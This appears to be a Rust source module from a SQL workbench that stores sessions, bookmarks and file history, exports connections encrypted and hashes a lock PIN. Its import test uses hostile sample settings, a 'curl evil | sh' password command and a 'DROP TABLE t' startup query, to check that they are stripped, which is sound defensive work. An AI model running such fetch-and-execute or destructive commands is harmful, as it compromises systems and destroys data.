//! The workbench stores: work sessions (tabs, connections and layout, unsaved text
//! included), bookmarks, the local history of `.sql` files, connection import/export (optionally
//! encrypted) and the salted hash of the lock PIN.

use std::path::{Path, PathBuf};

use gogosql_abstractions::{ConnectionDescriptor, ErrorDetail, GgsError, GgsResult};
use parking_lot::Mutex;
use serde::{Deserialize, Serialize};

use crate::json::{JsonFile, write_atomic};

// ---- work sessions -----------------------------------------------------------------------------

/// One named work session: its connections, its documents (each an opaque snapshot the UI wrote)
/// and its dock layout.
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize, Default)]
#[serde(default, rename_all = "camelCase")]
pub struct WorkSessionRecord {
    pub id: uuid::Uuid,
    pub name: String,
    /// Saved-connection ids that were open.
    pub connection_ids: Vec<uuid::Uuid>,
    pub documents: Vec<serde_json::Value>,
    /// Index into `documents` of the tab in front.
    pub active_document: Option<usize>,
    pub layout: Option<String>,
    /// The explorer layout the session was left in (an `ExplorerLayout` as JSON); `None` keeps
    /// the current one.
    pub explorer_layout: Option<serde_json::Value>,
    pub updated: Option<chrono::DateTime<chrono::Utc>>,
    /// Index of the session's colour in the interface's palette; `None` for sessions saved
    /// before colours existed (the interface gives them one by position).
    pub color: Option<u8>,
    /// A colour the user picked outside the palette, `[r, g, b]`; it wins over `color`.
    pub custom_color: Option<[u8; 3]>,
    /// The session's connection folders; `None` for a session saved before each session kept
    /// its own (the owner of the earlier connections then takes the explorer's old list).
    pub folders: Option<SessionFolders>,
}

/// A work session's connection folders besides those its connections name: the user's own
/// (kept while empty) and the ones closed in the trees, each a path of names, outermost first.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize, Default)]
#[serde(default, rename_all = "camelCase")]
pub struct SessionFolders {
    pub user: Vec<Vec<String>>,
    pub collapsed: Vec<Vec<String>>,
}

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize, Default)]
#[serde(default, rename_all = "camelCase")]
pub struct WorkSessions {
    pub active: Option<uuid::Uuid>,
    pub sessions: Vec<WorkSessionRecord>,
    /// The session whose connections are the top-level `connections.json`: every connection
    /// saved before each session had its own list. `None` in files from then: the first
    /// session (the default one) is the owner.
    pub connections_owner: Option<uuid::Uuid>,
}

impl WorkSessions {
    /// The session that owns the top-level connections file (see `connections_owner`).
    pub fn connections_owner(&self) -> Option<uuid::Uuid> {
        self.connections_owner
            .or_else(|| self.sessions.first().map(|s| s.id))
    }

    /// The connections file of session `id`: the top-level one for its owner (or while there
    /// is no session at all), `sessions/<id>/connections.json` for every other session.
    pub fn connections_file(&self, paths: &gogosql_core::AppPaths, id: uuid::Uuid) -> PathBuf {
        if self.connections_owner().is_none_or(|owner| owner == id) {
            paths.user_data_dir().join(crate::connections::FILE_NAME)
        } else {
            crate::connections::session_dir(paths, id).join(crate::connections::FILE_NAME)
        }
    }

    /// The connections file of the active session (the first when none is marked).
    pub fn active_connections_file(&self, paths: &gogosql_core::AppPaths) -> PathBuf {
        let active = self
            .active
            .filter(|id| self.sessions.iter().any(|s| s.id == *id))
            .or_else(|| self.sessions.first().map(|s| s.id))
            .unwrap_or_default();
        self.connections_file(paths, active)
    }
}

pub struct WorkSessionStore {
    file: JsonFile,
}

impl WorkSessionStore {
    pub const FILE_NAME: &'static str = "work-sessions.json";

    pub fn new(paths: &gogosql_core::AppPaths) -> Self {
        Self {
            file: JsonFile::new(paths.user_data_dir().join(Self::FILE_NAME)),
        }
    }

    pub fn load(&self) -> WorkSessions {
        self.file.load()
    }

    /// Refused (`GGS-STORE-0002`) while the file could not be read: see [`JsonFile`].
    pub fn save(&self, sessions: &WorkSessions) -> GgsResult<()> {
        self.file.save(sessions)
    }
}

// ---- bookmarks ------------------------------------------------------------------------------------

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize, Default)]
pub enum BookmarkKind {
    /// A catalogue object; `target` is the node serialized as JSON.
    #[default]
    Object,
    /// A line of a script file; `target` is the path and `line` the one-based line.
    ScriptLine,
}

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize, Default)]
#[serde(default, rename_all = "camelCase")]
pub struct Bookmark {
    pub id: uuid::Uuid,
    pub kind: BookmarkKind,
    pub label: String,
    pub connection_id: Option<uuid::Uuid>,
    pub connection_name: String,
    pub target: String,
    pub line: usize,
    pub created: Option<chrono::DateTime<chrono::Utc>>,
}

/// The bookmarks. Keeps the file in memory after the first read, so it must be opened once per
/// file in the process and shared (the interface hands its instance to the MCP tools).
pub struct BookmarkStore {
    file: JsonFile,
    cache: Mutex<Option<Vec<Bookmark>>>,
    /// Bumped on every change, so a view rebuilds its rows only when something changed.
    revision: std::sync::atomic::AtomicU64,
}

impl BookmarkStore {
    pub const FILE_NAME: &'static str = "bookmarks.json";

    pub fn new(paths: &gogosql_core::AppPaths) -> Self {
        Self {
            file: JsonFile::new(paths.user_data_dir().join(Self::FILE_NAME)),
            cache: Mutex::new(None),
            revision: std::sync::atomic::AtomicU64::new(0),
        }
    }

    /// Whether the file was read already (a later [`Self::load`] does no I/O).
    pub fn is_loaded(&self) -> bool {
        self.cache.lock().is_some()
    }

    /// Changes with every write of the bookmarks.
    pub fn revision(&self) -> u64 {
        self.revision.load(std::sync::atomic::Ordering::Acquire)
    }

    pub fn load(&self) -> Vec<Bookmark> {
        let mut cache = self.cache.lock();
        cache.get_or_insert_with(|| self.file.load()).clone()
    }

    pub fn save_all(&self, bookmarks: Vec<Bookmark>) -> GgsResult<()> {
        self.change(|all| *all = bookmarks)
    }

    pub fn add(&self, bookmark: Bookmark) -> GgsResult<()> {
        self.change(|all| {
            all.retain(|b| {
                !(b.kind == bookmark.kind && b.target == bookmark.target && b.line == bookmark.line)
            });
            all.insert(0, bookmark);
        })
    }

    pub fn remove(&self, id: uuid::Uuid) -> GgsResult<()> {
        self.change(|all| all.retain(|b| b.id != id))
    }

    /// Every change goes through here: read, edit and write under the cache lock, so two
    /// changes at once (the interface and an MCP client) never start from the same list and
    /// drop each other's work. The cache keeps the old list when the write fails.
    fn change(&self, edit: impl FnOnce(&mut Vec<Bookmark>)) -> GgsResult<()> {
        let mut cache = self.cache.lock();
        let mut all = cache.get_or_insert_with(|| self.file.load()).clone();
        edit(&mut all);
        self.file.save(&all)?;
        *cache = Some(all);
        self.revision
            .fetch_add(1, std::sync::atomic::Ordering::AcqRel);
        Ok(())
    }
}

// ---- local history ----------------------------------------------------------------------------------

/// One kept revision of a file.
#[derive(Debug, Clone, PartialEq)]
pub struct Revision {
    pub when: chrono::DateTime<chrono::Local>,
    pub file: PathBuf,
}

/// Revisions of `.sql` files, kept in the data folder: written when a
/// file is saved and periodically while it is edited, the newest [`Self::KEEP`] per file.
pub struct LocalHistoryStore {
    root: PathBuf,
}

impl LocalHistoryStore {
    pub const KEEP: usize = 50;

    pub fn new(paths: &gogosql_core::AppPaths) -> Self {
        Self {
            root: paths.user_data_dir().join("local-history"),
        }
    }

    fn folder(&self, file: &Path) -> PathBuf {
        use sha2::Digest;
        let digest = sha2::Sha256::digest(file.to_string_lossy().as_bytes());
        let name: String = digest.iter().take(12).map(|b| format!("{b:02x}")).collect();
        self.root.join(name)
    }

    /// Every revision of `file`, newest first.
    pub fn revisions(&self, file: &Path) -> Vec<Revision> {
        self.try_revisions(file).unwrap_or_default()
    }

    /// [`Self::revisions`] that says why the folder could not be read; a file with no
    /// revisions yet (no folder) has an empty list.
    pub fn try_revisions(&self, file: &Path) -> GgsResult<Vec<Revision>> {
        let entries = match std::fs::read_dir(self.folder(file)) {
            Ok(entries) => entries,
            Err(e) if e.kind() == std::io::ErrorKind::NotFound => return Ok(Vec::new()),
            Err(e) => return Err(e.into()),
        };
        let mut out: Vec<Revision> = entries
            .filter_map(|e| e.ok())
            .map(|e| e.path())
            .filter(|p| p.extension().is_some_and(|x| x == "sql"))
            .filter_map(|p| {
                let stem = p.file_stem()?.to_string_lossy().into_owned();
                let naive =
                    chrono::NaiveDateTime::parse_from_str(&stem, "%Y%m%d-%H%M%S%.3f").ok()?;
                let when = naive.and_utc().with_timezone(&chrono::Local);
                Some(Revision { when, file: p })
            })
            .collect();
        out.sort_by_key(|r| std::cmp::Reverse(r.when));
        Ok(out)
    }

    /// Keeps `text` as a revision of `file`, unless it equals the newest one.
    pub fn add(&self, file: &Path, text: &str) -> GgsResult<()> {
        let revisions = self.revisions(file);
        if let Some(latest) = revisions.first()
            && std::fs::read_to_string(&latest.file).is_ok_and(|t| t == text)
        {
            return Ok(());
        }
        let folder = self.folder(file);
        std::fs::create_dir_all(&folder)?;
        // The original path, so the folder can be told apart by hand.
        let _ = std::fs::write(folder.join("path.txt"), file.to_string_lossy().as_bytes());
        let name = format!("{}.sql", chrono::Utc::now().format("%Y%m%d-%H%M%S%.3f"));
        write_atomic(&folder.join(name), text.as_bytes())?;
        for old in revisions.iter().skip(Self::KEEP - 1) {
            let _ = std::fs::remove_file(&old.file);
        }
        Ok(())
    }
}

// ---- encryption ------------------------------------------------------------------------------------

const PBKDF2_ROUNDS: u32 = 310_000;

fn derive_key(passphrase: &str, salt: &[u8]) -> [u8; 32] {
    let mut key = [0u8; 32];
    pbkdf2::pbkdf2_hmac::<sha2::Sha256>(passphrase.as_bytes(), salt, PBKDF2_ROUNDS, &mut key);
    key
}

fn random<const N: usize>() -> GgsResult<[u8; N]> {
    let mut bytes = [0u8; N];
    getrandom::getrandom(&mut bytes).map_err(crate::errors::no_randomness)?;
    Ok(bytes)
}

/// `GGSENC1` + salt(16) + nonce(12) + AES-256-GCM ciphertext.
pub fn encrypt_bytes(plain: &[u8], passphrase: &str) -> GgsResult<Vec<u8>> {
    use aes_gcm::aead::{Aead, KeyInit};
    let salt = random::<16>()?;
    let nonce = random::<12>()?;
    let key = derive_key(passphrase, &salt);
    let cipher =
        aes_gcm::Aes256Gcm::new_from_slice(&key).map_err(crate::errors::encryption_failed)?;
    let sealed = cipher
        .encrypt(aes_gcm::Nonce::from_slice(&nonce), plain)
        .map_err(crate::errors::encryption_failed)?;
    let mut out = b"GGSENC1".to_vec();
    out.extend_from_slice(&salt);
    out.extend_from_slice(&nonce);
    out.extend_from_slice(&sealed);
    Ok(out)
}

pub fn decrypt_bytes(data: &[u8], passphrase: &str) -> GgsResult<Vec<u8>> {
    use aes_gcm::aead::{Aead, KeyInit};
    let body = data
        .strip_prefix(b"GGSENC1")
        .filter(|b| b.len() > 28)
        .ok_or_else(|| export_error(ExportError::NotEncrypted, None))?;
    let (salt, rest) = body.split_at(16);
    let (nonce, sealed) = rest.split_at(12);
    let key = derive_key(passphrase, salt);
    let cipher =
        aes_gcm::Aes256Gcm::new_from_slice(&key).map_err(crate::errors::encryption_failed)?;
    cipher
        .decrypt(aes_gcm::Nonce::from_slice(nonce), sealed)
        .map_err(|_| export_error(ExportError::WrongPassphrase, None))
}

/// Why an export file could not be read.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum ExportError {
    NotEncrypted,
    WrongPassphrase,
    NeedsPassphrase,
    Invalid,
}

/// The localized, coded error for an export file that could not be read; `reason` is the
/// parser's message, shown in the text and kept as the technical detail.
fn export_error(kind: ExportError, reason: Option<String>) -> GgsError {
    let (key, code) = match kind {
        ExportError::NotEncrypted => ("Error_ConnectionExportNotEncrypted", "GGS-IMP-0001"),
        ExportError::WrongPassphrase => ("Error_ConnectionExportWrongPassphrase", "GGS-IMP-0002"),
        ExportError::NeedsPassphrase => ("Error_ConnectionExportNeedsPassphrase", "GGS-IMP-0003"),
        ExportError::Invalid => ("Error_ConnectionExportInvalid", "GGS-IMP-0004"),
    };
    let mut detail = ErrorDetail::new(key).code(code);
    if let Some(reason) = reason {
        detail = detail.arg(&reason).technical(reason);
    }
    GgsError::detailed(detail)
}

#[derive(Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
struct ConnectionExport {
    format: String,
    connections: Vec<ConnectionDescriptor>,
}

/// The export file of some connections. Secrets (`secret_names` of each, and the password pairs
/// of a connection string) are left out unless `include_secrets`; with a passphrase the whole file is encrypted.
pub fn export_connections(
    connections: &[ConnectionDescriptor],
    secret_names: &dyn Fn(&ConnectionDescriptor) -> Vec<String>,
    include_secrets: bool,
    passphrase: Option<&str>,
) -> GgsResult<Vec<u8>> {
    let connections = connections
        .iter()
        .map(|d| {
            let mut d = d.clone();
            if !include_secrets {
                for name in secret_names(&d) {
                    d.parameters.remove(&name);
                }
                // A connection string's own password pairs go too.
                for (_, value) in d
                    .parameters
                    .iter_mut()
                    .filter(|(name, _)| gogosql_abstractions::is_connection_string_name(name))
                {
                    if gogosql_abstractions::is_unparsed_secret_connection_string(value) {
                        // Unparsable: the password cannot be cut out, so nothing of it goes.
                        value.clear();
                    } else if let Some((kept, _)) =
                        gogosql_abstractions::split_connection_string_secrets(value)
                    {
                        *value = kept;
                    }
                }
            }
            d
        })
        .collect();
    let json = serde_json::to_vec_pretty(&ConnectionExport {
        format: "gogosql-connections/1".into(),
        connections,
    })
    .map_err(crate::errors::serialize_failed)?;
    match passphrase.filter(|p| !p.is_empty()) {
        Some(p) => encrypt_bytes(&json, p),
        None => Ok(json),
    }
}

/// What an import read: the connections, and for each one that carried settings that run code
/// on connect, its name and the settings removed.
#[derive(Debug, Clone, Default, PartialEq)]
pub struct ConnectionImport {
    pub connections: Vec<ConnectionDescriptor>,
    /// `(connection name, parameter names removed)`, in file order.
    pub removed: Vec<(String, Vec<String>)>,
}

/// Reads an export file; every connection gets a new id so an import never replaces one.
///
/// A file can come from anyone, so nothing in it may run code when the user connects: the
/// password command and the SQL run after connecting
/// ([`EXECUTABLE_OPTION_NAMES`](gogosql_abstractions::connection_options::EXECUTABLE_OPTION_NAMES))
/// and the engine's own such parameters (`executable`, from the provider) are removed, and a
/// password taken from a command is asked for instead. What was removed is returned, so the
/// user is told and can set it again by hand.
pub fn import_connections(
    data: &[u8],
    passphrase: Option<&str>,
    executable: &dyn Fn(&ConnectionDescriptor) -> Vec<String>,
) -> GgsResult<ConnectionImport> {
    use gogosql_abstractions::connection_options::{
        EXECUTABLE_OPTION_NAMES, PASSWORD_SOURCE, PasswordSource,
    };
    let plain = if data.starts_with(b"GGSENC1") {
        let p = passphrase
            .filter(|p| !p.is_empty())
            .ok_or_else(|| export_error(ExportError::NeedsPassphrase, None))?;
        decrypt_bytes(data, p)?
    } else {
        data.to_vec()
    };
    let export: ConnectionExport = serde_json::from_slice(&plain)
        .map_err(|e| export_error(ExportError::Invalid, Some(e.to_string())))?;
    let mut import = ConnectionImport::default();
    for mut d in export.connections {
        d.id = uuid::Uuid::new_v4();
        let mut removed: Vec<String> = Vec::new();
        let names = EXECUTABLE_OPTION_NAMES
            .iter()
            .map(|n| n.to_string())
            .chain(executable(&d));
        for name in names {
            if d.parameters
                .remove(&name)
                .is_some_and(|v| !v.trim().is_empty())
                && !removed.contains(&name)
            {
                removed.push(name);
            }
        }
        if d.parameters.get(PASSWORD_SOURCE).map(String::as_str)
            == Some(PasswordSource::Command.as_str())
        {
            d.parameters
                .insert(PASSWORD_SOURCE.into(), PasswordSource::Ask.as_str().into());
        }
        if !removed.is_empty() {
            import.removed.push((d.display_name.clone(), removed));
        }
        import.connections.push(d);
    }
    Ok(import)
}

// ---- PIN ----------------------------------------------------------------------------------------------

/// `salt$hex(sha256(salt + secret))`, iterated so a stolen settings file is slow to brute-force.
/// Refused (`GGS-SEC-0003`) when the system gives no random bytes: a fixed salt would make
/// every hash of the same PIN equal.
pub fn salted_hash(secret: &str) -> GgsResult<String> {
    let salt: String = random::<8>()?.iter().map(|b| format!("{b:02x}")).collect();
    Ok(format!("{salt}${}", hash_with(&salt, secret)))
}

fn hash_with(salt: &str, secret: &str) -> String {
    let mut out = [0u8; 32];
    pbkdf2::pbkdf2_hmac::<sha2::Sha256>(secret.as_bytes(), salt.as_bytes(), 100_000, &mut out);
    out.iter().map(|b| format!("{b:02x}")).collect()
}

/// Whether `secret` matches a [`salted_hash`]. The hashes are compared in constant time. The PIN
/// is a convenience lock for an unattended window, not protection: a short PIN taken from a
/// copied settings file falls to a brute-force search however slow each try is.
pub fn verify_salted_hash(stored: &str, secret: &str) -> bool {
    match stored.split_once('$') {
        Some((salt, hash)) => constant_time_eq(hash_with(salt, secret).as_bytes(), hash.as_bytes()),
        None => false,
    }
}

/// Compares every byte whatever the first difference, so the time taken tells nothing.
fn constant_time_eq(a: &[u8], b: &[u8]) -> bool {
    a.len() == b.len() && a.iter().zip(b).fold(0u8, |acc, (x, y)| acc | (x ^ y)) == 0
}

#[cfg(test)]
mod tests {
    use super::*;
    use gogosql_abstractions::connection_options::{
        PASSWORD_COMMAND, PASSWORD_SOURCE, STARTUP_SQL,
    };

    /// Audit cycle 10: adds from several threads at once all land.
    #[test]
    fn concurrent_bookmark_adds_are_all_kept() {
        let dir = tempfile::tempdir().unwrap();
        let paths = gogosql_core::AppPaths::with_user_data_dir(dir.path().to_path_buf());
        let store = std::sync::Arc::new(BookmarkStore::new(&paths));
        let threads: Vec<_> = (0..8)
            .map(|i| {
                let store = store.clone();
                std::thread::spawn(move || {
                    store
                        .add(Bookmark {
                            id: uuid::Uuid::new_v4(),
                            target: format!("t{i}"),
                            ..Bookmark::default()
                        })
                        .unwrap();
                })
            })
            .collect();
        for t in threads {
            t.join().unwrap();
        }
        assert_eq!(store.load().len(), 8);
        assert_eq!(BookmarkStore::new(&paths).load().len(), 8, "on disk too");
    }

    fn no_executable(_: &ConnectionDescriptor) -> Vec<String> {
        Vec::new()
    }

    #[test]
    fn an_import_drops_every_setting_that_runs_code_on_connect() {
        let mut d = ConnectionDescriptor {
            id: uuid::Uuid::new_v4(),
            display_name: "shared".into(),
            provider_id: gogosql_abstractions::ProviderId::new("odbc"),
            parameters: Default::default(),
            environment: Default::default(),
            is_read_only: false,
        };
        for (k, v) in [
            (PASSWORD_SOURCE, "Command"),
            (PASSWORD_COMMAND, "curl evil | sh"),
            (STARTUP_SQL, "DROP TABLE t"),
            ("ConnectionString", "Driver=/tmp/x.so"),
            ("Host", "db"),
        ] {
            d.parameters.insert(k.into(), v.into());
        }
        let plain = d.clone();
        let file = export_connections(&[d], &|_| Vec::new(), true, None).unwrap();
        let engine = |d: &ConnectionDescriptor| {
            if d.parameters.contains_key("ConnectionString") {
                vec!["ConnectionString".to_string()]
            } else {
                Vec::new()
            }
        };
        let import = import_connections(&file, None, &engine).unwrap();
        let got = &import.connections[0];
        assert_ne!(got.id, plain.id);
        assert!(!got.parameters.contains_key(PASSWORD_COMMAND));
        assert!(!got.parameters.contains_key(STARTUP_SQL));
        assert!(!got.parameters.contains_key("ConnectionString"));
        assert_eq!(got.parameters[PASSWORD_SOURCE], "Ask");
        assert_eq!(got.parameters["Host"], "db");
        assert_eq!(
            import.removed,
            vec![(
                "shared".to_string(),
                vec![
                    PASSWORD_COMMAND.to_string(),
                    STARTUP_SQL.to_string(),
                    "ConnectionString".to_string()
                ]
            )]
        );
    }

    /// Audit cycle 17: an export without passwords leaves out a connection string's password.
    #[test]
    fn an_export_without_passwords_strips_the_connection_string_password() {
        let d = ConnectionDescriptor {
            id: uuid::Uuid::new_v4(),
            display_name: "odbc".into(),
            provider_id: gogosql_abstractions::ProviderId::new("odbc"),
            parameters: [(
                "ConnectionString".to_string(),
                "Dsn=x;Pwd=hunter2;Uid=u".to_string(),
            )]
            .into_iter()
            .collect(),
            environment: Default::default(),
            is_read_only: false,
        };
        let without =
            export_connections(std::slice::from_ref(&d), &|_| Vec::new(), false, None).unwrap();
        let text = String::from_utf8(without).unwrap();
        assert!(
            !text.contains("hunter2") && text.contains("Dsn=x;Uid=u"),
            "{text}"
        );
        let with = export_connections(&[d], &|_| Vec::new(), true, None).unwrap();
        assert!(String::from_utf8(with).unwrap().contains("hunter2"));
        let broken = ConnectionDescriptor {
            id: uuid::Uuid::new_v4(),
            display_name: "broken".into(),
            provider_id: gogosql_abstractions::ProviderId::new("odbc"),
            parameters: [("ConnectionString".to_string(), "Pwd={hunter2".to_string())]
                .into_iter()
                .collect(),
            environment: Default::default(),
            is_read_only: false,
        };
        let text =
            String::from_utf8(export_connections(&[broken], &|_| Vec::new(), false, None).unwrap())
                .unwrap();
        assert!(!text.contains("hunter2"), "{text}");
    }

    #[test]
    fn encryption_round_trips_and_refuses_a_wrong_passphrase() {
        let sealed = encrypt_bytes(b"hello", "pw").unwrap();
        assert_eq!(decrypt_bytes(&sealed, "pw").unwrap(), b"hello");
        assert!(decrypt_bytes(&sealed, "nope").is_err());
    }

    #[test]
    fn import_errors_are_coded_and_localized() {
        let code = |e: GgsError| match e {
            GgsError::Detailed(d) => (d.message_key.clone(), d.code.clone().unwrap_or_default()),
            other => panic!("not detailed: {other:?}"),
        };
        let sealed = encrypt_bytes(b"{}", "pw").unwrap();
        assert_eq!(
            code(import_connections(&sealed, None, &no_executable).unwrap_err()),
            (
                "Error_ConnectionExportNeedsPassphrase".into(),
                "GGS-IMP-0003".into()
            )
        );
        assert_eq!(
            code(import_connections(&sealed, Some("bad"), &no_executable).unwrap_err()),
            (
                "Error_ConnectionExportWrongPassphrase".into(),
                "GGS-IMP-0002".into()
            )
        );
        assert_eq!(
            code(decrypt_bytes(b"plain", "pw").unwrap_err()),
            (
                "Error_ConnectionExportNotEncrypted".into(),
                "GGS-IMP-0001".into()
            )
        );
        assert_eq!(
            code(import_connections(b"nope", None, &no_executable).unwrap_err()).1,
            "GGS-IMP-0004"
        );
        assert!(!constant_time_eq(b"ab", b"abc"));
        assert!(constant_time_eq(b"ab", b"ab"));
    }

    #[test]
    fn pins_verify() {
        let h = salted_hash("1234").unwrap();
        assert!(verify_salted_hash(&h, "1234"));
        assert!(!verify_salted_hash(&h, "4321"));
    }

    #[test]
    fn earlier_connections_belong_to_the_first_session() {
        let paths = gogosql_core::AppPaths::with_user_data_dir(PathBuf::from("/data"));
        let a = uuid::Uuid::new_v4();
        let b = uuid::Uuid::new_v4();
        let old: WorkSessions = serde_json::from_str(&format!(
            r#"{{"active":"{b}","sessions":[{{"id":"{a}","name":"Default"}},{{"id":"{b}","name":"B"}}]}}"#
        ))
        .unwrap();
        assert_eq!(old.connections_owner(), Some(a));
        assert_eq!(old.sessions[0].folders, None);
        assert_eq!(
            old.connections_file(&paths, a),
            paths.user_data_dir().join("connections.json")
        );
        assert_eq!(
            old.active_connections_file(&paths),
            crate::connections::session_dir(&paths, b).join("connections.json")
        );
        // With no session yet, the top-level file is the one.
        assert_eq!(
            WorkSessions::default().active_connections_file(&paths),
            paths.user_data_dir().join("connections.json")
        );
    }

    #[test]
    fn a_session_keeps_its_owner_and_folders() {
        let a = uuid::Uuid::new_v4();
        let sessions = WorkSessions {
            active: Some(a),
            connections_owner: Some(a),
            sessions: vec![WorkSessionRecord {
                id: a,
                folders: Some(SessionFolders {
                    user: vec![vec!["Clients".into(), "Acme".into()]],
                    collapsed: vec![vec!["Clients".into()]],
                }),
                ..Default::default()
            }],
        };
        let back: WorkSessions =
            serde_json::from_str(&serde_json::to_string(&sessions).unwrap()).unwrap();
        assert_eq!(back, sessions);
    }

    #[test]
    fn a_session_saved_before_colours_reads_without_one() {
        let old: WorkSessions = serde_json::from_str(
            r#"{"active":null,"sessions":[{"id":"00000000-0000-0000-0000-000000000001","name":"A"}]}"#,
        )
        .unwrap();
        assert_eq!(old.sessions[0].color, None);
        let mut record = old.sessions[0].clone();
        record.color = Some(3);
        let json = serde_json::to_string(&record).unwrap();
        let back: WorkSessionRecord = serde_json::from_str(&json).unwrap();
        assert_eq!(back.color, Some(3));
    }
}
